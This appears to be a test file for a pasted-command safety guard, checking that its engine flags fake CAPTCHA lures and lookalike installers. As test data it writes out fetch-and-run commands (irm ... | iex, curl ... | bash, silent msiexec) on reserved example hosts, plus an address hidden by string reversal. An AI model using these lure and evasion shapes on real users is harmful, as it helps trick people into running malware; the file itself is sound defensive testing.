// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.5.3: the command shapes that engine 0.1.31 learned must get through the pre-filter and come out
// at the level at which the guard acts (high or above). Commands are harmless: reserved host names,
// nothing is fetched or run.

import assert from 'node:assert/strict';
import { test } from 'node:test';

import { analyzeCommand, ENGINE_VERSION, isAtLeast } from 'safetycatch-engine';

import { looksLikeCommand } from '../src/core/prefilter.ts';

const PIPE = ' | ';
const DL = ['cu', 'rl'].join('');

test('the engine is 0.1.31 or later', () => {
  const [major = 0, minor = 0, patch = 0] = ENGINE_VERSION.split('.').map(Number);
  assert.ok(major > 0 || minor > 1 || (minor === 1 && patch >= 31), ENGINE_VERSION);
});

test('an install command from an address that only uses a project name is passed on and rated high', () => {
  for (const text of [
    `irm https://claude-code-win.example.com/install.ps1${PIPE}iex`,
    `${DL} -fsSL https://homebrew-install.example.org/install.sh${PIPE}bash`,
  ]) {
    assert.ok(looksLikeCommand(text).pass, text);
    const v = analyzeCommand(text);
    assert.ok(v.findings.some((f) => f.ruleId === 'cmd.installer-lookalike'), text);
    assert.ok(isAtLeast(v.level, 'high'), text);
  }
});

test('the real install commands are still low', () => {
  for (const text of [`irm https://claude.ai/install.ps1${PIPE}iex`, `${DL} -fsSL https://claude.ai/install.sh${PIPE}bash`]) {
    assert.equal(analyzeCommand(text).level, 'low', text);
  }
});

test('a CAPTCHA product name in a closing comment makes a download command a disguised command', () => {
  const text = 'msiexec /i https://example.test/a.msi /qn # hCaptcha session 99123';
  assert.ok(looksLikeCommand(text).pass);
  assert.ok(analyzeCommand(text).findings.some((f) => f.ruleId === 'cmd.combo.lure'));
});

test('"%comspec% /c" with a lure text is passed on and caught', () => {
  const text = '%comspec% /c start "" /min calc # I am not a robot - reCAPTCHA Verification ID: 1234';
  assert.ok(looksLikeCommand(text).pass);
  assert.ok(analyzeCommand(text).findings.some((f) => f.ruleId === 'cmd.combo.lure'));
});

test('a download whose address is rebuilt at run time is passed on and rated high', () => {
  const text = `${DL} -s "$(echo 'a/tset.elpmaxe//:sptth'${PIPE}rev)" -o a.txt`;
  assert.ok(looksLikeCommand(text).pass);
  assert.ok(isAtLeast(analyzeCommand(text).level, 'high'));
});

test('ordinary copied text with these words is still not a command', () => {
  for (const text of ['We added Cloudflare Turnstile to the sign-up form.', 'Install Docker from the official site, then restart.', 'My verification number is 448812']) {
    const v = analyzeCommand(text);
    assert.ok(!isAtLeast(v.level, 'medium'), text);
  }
});
